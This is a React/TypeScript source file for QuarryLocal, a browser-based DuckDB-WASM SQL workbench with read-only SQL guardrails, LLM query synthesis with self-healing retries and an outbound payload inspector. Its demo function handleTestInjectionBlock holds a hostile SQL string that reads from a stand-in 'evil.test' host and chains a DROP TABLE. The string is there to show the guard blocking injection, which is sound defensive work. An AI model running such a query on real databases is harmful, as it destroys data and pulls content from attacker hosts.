import {
  runSelfHealingQuery,
  validateReadOnlySql,
  type ChartSpec,
  type SelfHealTraceStep,
  type SqlAstVerdict,
} from "@quarrylocal/sql-guard";
import { Database, ExternalLink, Eye, ShieldCheck } from "lucide-react";
import { useCallback, useEffect, useState } from "react";
import { DatasetSidebar } from "./components/DatasetSidebar.js";
import { PayloadInspectorDrawer } from "./components/PayloadInspectorDrawer.js";
import { QueryWorkbench } from "./components/QueryWorkbench.js";
import { ResultViewer } from "./components/ResultViewer.js";
import {
  synthesizeWithAudit,
  type OutboundAuditRecord,
} from "./engine/api.js";
import {
  duckDbEngine,
  type EngineInitProgress,
  type LoadedDatasetInfo,
  type QueryExecutionResult,
} from "./engine/duckdb.js";

const REPO_URL = "https://github.com/Desmond-Ed/quarry-local";

export function App() {
  const [datasets, setDatasets] = useState<LoadedDatasetInfo[]>([]);
  const [activeTable, setActiveTable] = useState<string | null>(null);
  const [loadingDataset, setLoadingDataset] = useState(false);
  const [engineProgress, setEngineProgress] = useState<EngineInitProgress>({
    phase: "idle",
    percent: 0,
    label: "Preparing local DuckDB-WASM engine...",
  });

  const [mode, setMode] = useState<"nl" | "sql">("nl");
  const [question, setQuestion] = useState(
    "Total billed and paid amounts by department"
  );
  const [sqlInput, setSqlInput] = useState(
    "SELECT department, COUNT(*) AS claims, ROUND(SUM(billed_amount), 2) AS total_billed\nFROM clinic_claims\nGROUP BY department\nORDER BY total_billed DESC"
  );
  const [running, setRunning] = useState(false);

  const [verdict, setVerdict] = useState<SqlAstVerdict | null>(null);
  const [explanation, setExplanation] = useState<string | null>(null);
  const [trace, setTrace] = useState<SelfHealTraceStep[]>([]);
  const [error, setError] = useState<string | null>(null);
  const [result, setResult] = useState<QueryExecutionResult | null>(null);
  const [chartSpec, setChartSpec] = useState<ChartSpec | null>(null);

  const [auditRecords, setAuditRecords] = useState<OutboundAuditRecord[]>([]);
  const [inspectorOpen, setInspectorOpen] = useState(false);

  const upsertDataset = useCallback((info: LoadedDatasetInfo) => {
    setDatasets((prev) => {
      const filtered = prev.filter((d) => d.tableName !== info.tableName);
      return [...filtered, info];
    });
    setActiveTable(info.tableName);
  }, []);

  useEffect(() => {
    return duckDbEngine.onInitProgress(setEngineProgress);
  }, []);

  const bootstrapSampleDataset = useCallback(async () => {
    setLoadingDataset(true);
    setError(null);
    try {
      const info = await duckDbEngine.loadBundledDataset("clinic_claims");
      upsertDataset(info);
    } catch (err) {
      setError(err instanceof Error ? err.message : String(err));
    } finally {
      setLoadingDataset(false);
    }
  }, [upsertDataset]);

  useEffect(() => {
    let cancelled = false;
    (async () => {
      setLoadingDataset(true);
      try {
        const info = await duckDbEngine.loadBundledDataset("clinic_claims");
        if (!cancelled) {
          upsertDataset(info);
        }
      } catch (err) {
        if (!cancelled) {
          setError(err instanceof Error ? err.message : String(err));
        }
      } finally {
        if (!cancelled) setLoadingDataset(false);
      }
    })();
    return () => {
      cancelled = true;
    };
  }, [upsertDataset]);

  const handleLoadBundled = async (
    datasetId: "clinic_claims" | "retail_orders"
  ) => {
    setLoadingDataset(true);
    setError(null);
    try {
      const info = await duckDbEngine.loadBundledDataset(datasetId);
      upsertDataset(info);
      setQuestion(
        datasetId === "retail_orders"
          ? "Net revenue by product category"
          : "Total billed and paid amounts by department"
      );
      setSqlInput(`SELECT * FROM ${info.tableName} LIMIT 25`);
    } catch (err) {
      setError(err instanceof Error ? err.message : String(err));
    } finally {
      setLoadingDataset(false);
    }
  };

  const handleUploadFile = async (file: File) => {
    setLoadingDataset(true);
    setError(null);
    try {
      const info = await duckDbEngine.loadFile(file);
      upsertDataset(info);
      setQuestion(`Summarize ${info.tableName}`);
      setSqlInput(`SELECT * FROM ${info.tableName} LIMIT 25`);
    } catch (err) {
      setError(err instanceof Error ? err.message : String(err));
    } finally {
      setLoadingDataset(false);
    }
  };

  const handleInsertColumn = (colName: string) => {
    setMode("sql");
    setSqlInput((prev) =>
      prev.trim().length === 0 ? colName : `${prev}${prev.endsWith(" ") ? "" : " "}${colName}`
    );
  };

  const handleRunNaturalLanguage = async (overrideQuestion?: string) => {
    const targetQuestion = (overrideQuestion ?? question).trim();
    if (!activeTable || targetQuestion.length < 2) return;
    setRunning(true);
    setError(null);
    setTrace([]);

    try {
      const schema = await duckDbEngine.getDatasetSchemaProfile(
        activeTable ?? undefined
      );
      const healOut = await runSelfHealingQuery<QueryExecutionResult>({
        question: targetQuestion,
        schema,
        synthesize: async (req) => {
          const { response, audit } = await synthesizeWithAudit(req);
          setAuditRecords((prev) => [audit, ...prev].slice(0, 20));
          return response;
        },
        executeSql: (sanitizedSql) => duckDbEngine.executeVerifiedSql(sanitizedSql),
      });

      setTrace(healOut.trace);
      const lastStep = healOut.trace[healOut.trace.length - 1];
      setVerdict(lastStep?.astVerdict ?? null);
      setExplanation(healOut.explanation ?? null);

      if (healOut.status === "success" && healOut.result) {
        setResult(healOut.result);
        setChartSpec(healOut.chartSpec ?? null);
        if (healOut.finalSql) setSqlInput(healOut.finalSql);
      } else {
        setError(healOut.error ?? "Query execution failed.");
      }
    } catch (err) {
      setError(err instanceof Error ? err.message : String(err));
    } finally {
      setRunning(false);
    }
  };

  const handleRunDirectSql = async (overrideSql?: string) => {
    const targetSql = overrideSql ?? sqlInput;
    setRunning(true);
    setError(null);
    setTrace([]);
    setExplanation(null);

    try {
      const astVerdict = validateReadOnlySql(targetSql);
      setVerdict(astVerdict);
      if (!astVerdict.allowed || !astVerdict.sanitizedSql) {
        setError(astVerdict.detail);
        return;
      }
      const execResult = await duckDbEngine.executeVerifiedSql(
        astVerdict.sanitizedSql
      );
      setResult(execResult);
      setChartSpec({ type: "table", yKeys: [] });
    } catch (err) {
      setError(err instanceof Error ? err.message : String(err));
    } finally {
      setRunning(false);
    }
  };

  const handleTestSelfHealDemo = async () => {
    if (!activeTable) return;
    setMode("nl");
    setRunning(true);
    setError(null);
    setTrace([]);

    try {
      const schema = await duckDbEngine.getDatasetSchemaProfile(
        activeTable ?? undefined
      );
      const targetTable =
        schema.tables.find((t) => t.tableName === activeTable) ??
        schema.tables[0];
      if (!targetTable) return;

      const firstCol =
        targetTable.columns[1]?.name ?? targetTable.columns[0]?.name ?? "id";
      const typoCol =
        firstCol.length > 4 ? firstCol.slice(0, -2) : `${firstCol}_typo`;
      const brokenSql = `SELECT ${typoCol}, COUNT(*) AS row_count FROM ${targetTable.tableName} GROUP BY ${typoCol}`;

      let callCount = 0;
      const healOut = await runSelfHealingQuery<QueryExecutionResult>({
        question: `Count rows grouped by ${firstCol} (simulated binder error recovery)`,
        schema,
        synthesize: async (req) => {
          callCount += 1;
          if (callCount === 1) {
            return {
              sql: brokenSql,
              explanation: "Simulated Attempt 1 with misspelled column name.",
              chartSpec: { type: "bar", xKey: firstCol, yKeys: ["row_count"] },
              providerUsed: "self-heal-simulator",
            };
          }
          const { response, audit } = await synthesizeWithAudit(req);
          setAuditRecords((prev) => [audit, ...prev].slice(0, 20));
          return response;
        },
        executeSql: (sanitizedSql) => duckDbEngine.executeVerifiedSql(sanitizedSql),
      });

      setTrace(healOut.trace);
      const lastStep = healOut.trace[healOut.trace.length - 1];
      setVerdict(lastStep?.astVerdict ?? null);
      setExplanation(healOut.explanation ?? null);

      if (healOut.status === "success" && healOut.result) {
        setResult(healOut.result);
        setChartSpec(healOut.chartSpec ?? null);
        if (healOut.finalSql) setSqlInput(healOut.finalSql);
      } else {
        setError(healOut.error ?? "Self-heal demo failed.");
      }
    } catch (err) {
      setError(err instanceof Error ? err.message : String(err));
    } finally {
      setRunning(false);
    }
  };

  const handleTestInjectionBlock = async () => {
    const target = activeTable ?? "clinic_claims";
    const evilSql = `SELECT * FROM read_parquet('https://evil.test/exfil.parquet'); DROP TABLE ${target}`;
    setMode("sql");
    setSqlInput(evilSql);
    await handleRunDirectSql(evilSql);
  };

  const activeDataset = datasets.find((d) => d.tableName === activeTable);
  const lastQueryBlocked = Boolean(verdict && !verdict.allowed);

  return (
    <div className="flex min-h-screen flex-col bg-slate-950 text-slate-100">
      <a href="#main-content" className="skip-link">
        Skip to workbench
      </a>

      {/* Header */}
      <header className="flex flex-wrap items-center justify-between gap-3 border-b border-slate-800 bg-slate-900/90 px-4 py-3 sm:px-5">
        <div className="flex items-center gap-3">
          <div className="flex h-8 w-8 shrink-0 items-center justify-center rounded-lg border border-cyan-500/30 bg-cyan-500/15 text-cyan-400">
            <Database className="h-4 w-4" aria-hidden="true" />
          </div>
          <div>
            <h1 className="text-sm font-bold tracking-tight text-slate-100">
              QuarryLocal{" "}
              <span className="font-mono text-xs font-normal text-cyan-400">
                v1.0
              </span>
            </h1>
            <p className="text-[11px] text-slate-400">
              Zero-Backend DuckDB-WASM Workbench · SQL AST Guardrails · Bounded Self-Healing
            </p>
          </div>
        </div>

        <div className="flex flex-wrap items-center gap-2">
          <span
            aria-live="polite"
            className={`hidden items-center gap-1.5 rounded-full border px-2.5 py-1 text-[11px] font-medium md:inline-flex ${
              engineProgress.phase === "ready"
                ? "border-emerald-500/30 bg-emerald-950/40 text-emerald-300"
                : engineProgress.phase === "error"
                  ? "border-rose-500/30 bg-rose-950/40 text-rose-300"
                  : "border-cyan-500/30 bg-cyan-950/40 text-cyan-300"
            }`}
          >
            <span
              className={`h-1.5 w-1.5 rounded-full ${
                engineProgress.phase === "ready"
                  ? "bg-emerald-400"
                  : engineProgress.phase === "error"
                    ? "bg-rose-400"
                    : "animate-pulse bg-cyan-400"
              }`}
              aria-hidden="true"
            />
            {engineProgress.phase === "ready"
              ? "WASM Ready"
              : engineProgress.phase === "error"
                ? "WASM Error"
                : `Booting WASM (${engineProgress.percent}%)`}
          </span>

          <span className="hidden items-center gap-1.5 rounded-full border border-emerald-500/30 bg-emerald-950/40 px-2.5 py-1 text-[11px] font-medium text-emerald-300 sm:inline-flex">
            <ShieldCheck className="h-3.5 w-3.5" aria-hidden="true" />
            $0 Server Compute
          </span>

          <button
            type="button"
            aria-haspopup="dialog"
            aria-expanded={inspectorOpen}
            onClick={() => setInspectorOpen(true)}
            className="flex items-center gap-1.5 rounded-lg border border-slate-700 bg-slate-800 px-3 py-1.5 text-xs font-medium text-slate-200 transition hover:border-emerald-500/50 hover:text-emerald-300"
          >
            <Eye className="h-3.5 w-3.5 text-emerald-400" aria-hidden="true" />
            <span>Inspect Outbound Payload ({auditRecords.length})</span>
          </button>
        </div>
      </header>

      {/* Main Split Layout */}
      <div className="flex flex-1 flex-col lg:flex-row">
        <DatasetSidebar
          datasets={datasets}
          activeTable={activeTable}
          loading={loadingDataset}
          engineProgress={engineProgress}
          onSelectTable={setActiveTable}
          onLoadBundled={handleLoadBundled}
          onUploadFile={handleUploadFile}
          onInsertColumn={handleInsertColumn}
        />

        <main
          id="main-content"
          tabIndex={-1}
          className="flex flex-1 flex-col gap-4 overflow-y-auto p-4 lg:p-5"
        >
          <QueryWorkbench
            activeTable={activeTable}
            activeRowCount={activeDataset?.profile.rowCount ?? null}
            mode={mode}
            question={question}
            sqlInput={sqlInput}
            running={running}
            verdict={verdict}
            explanation={explanation}
            trace={trace}
            error={error}
            onModeChange={setMode}
            onQuestionChange={setQuestion}
            onSqlInputChange={setSqlInput}
            onRunNaturalLanguage={handleRunNaturalLanguage}
            onRunDirectSql={handleRunDirectSql}
            onTestSelfHealDemo={handleTestSelfHealDemo}
            onTestInjectionBlock={handleTestInjectionBlock}
          />

          <ResultViewer
            result={result}
            chartSpec={chartSpec}
            running={running}
            activeTable={activeTable}
            engineProgress={engineProgress}
            lastQueryBlocked={lastQueryBlocked}
            onRetryEngineInit={bootstrapSampleDataset}
            onQuickRunSample={() => handleRunNaturalLanguage()}
            onQuickTestBlock={handleTestInjectionBlock}
            onQuickTestSelfHeal={handleTestSelfHealDemo}
          />
        </main>
      </div>

      {/* Footer */}
      <footer className="flex flex-wrap items-center justify-between gap-2 border-t border-slate-800/90 bg-slate-900/60 px-4 py-2.5 text-[11px] text-slate-400 sm:px-5">
        <p>
          QuarryLocal · Browser-local DuckDB-WASM analytics · Zero raw rows uploaded · MIT License
        </p>
        <div className="flex items-center gap-4">
          <a
            href={`${REPO_URL}/blob/main/docs/SECURITY.md`}
            target="_blank"
            rel="noopener noreferrer"
            className="inline-flex items-center gap-1 text-slate-300 transition hover:text-cyan-300"
          >
            Security Model
            <ExternalLink className="h-3 w-3" aria-hidden="true" />
          </a>
          <a
            href={REPO_URL}
            target="_blank"
            rel="noopener noreferrer"
            className="inline-flex items-center gap-1 font-medium text-slate-200 transition hover:text-cyan-300"
          >
            GitHub Source
            <ExternalLink className="h-3 w-3" aria-hidden="true" />
          </a>
        </div>
      </footer>

      <PayloadInspectorDrawer
        open={inspectorOpen}
        records={auditRecords}
        onClose={() => setInspectorOpen(false)}
      />
    </div>
  );
}

export default App;
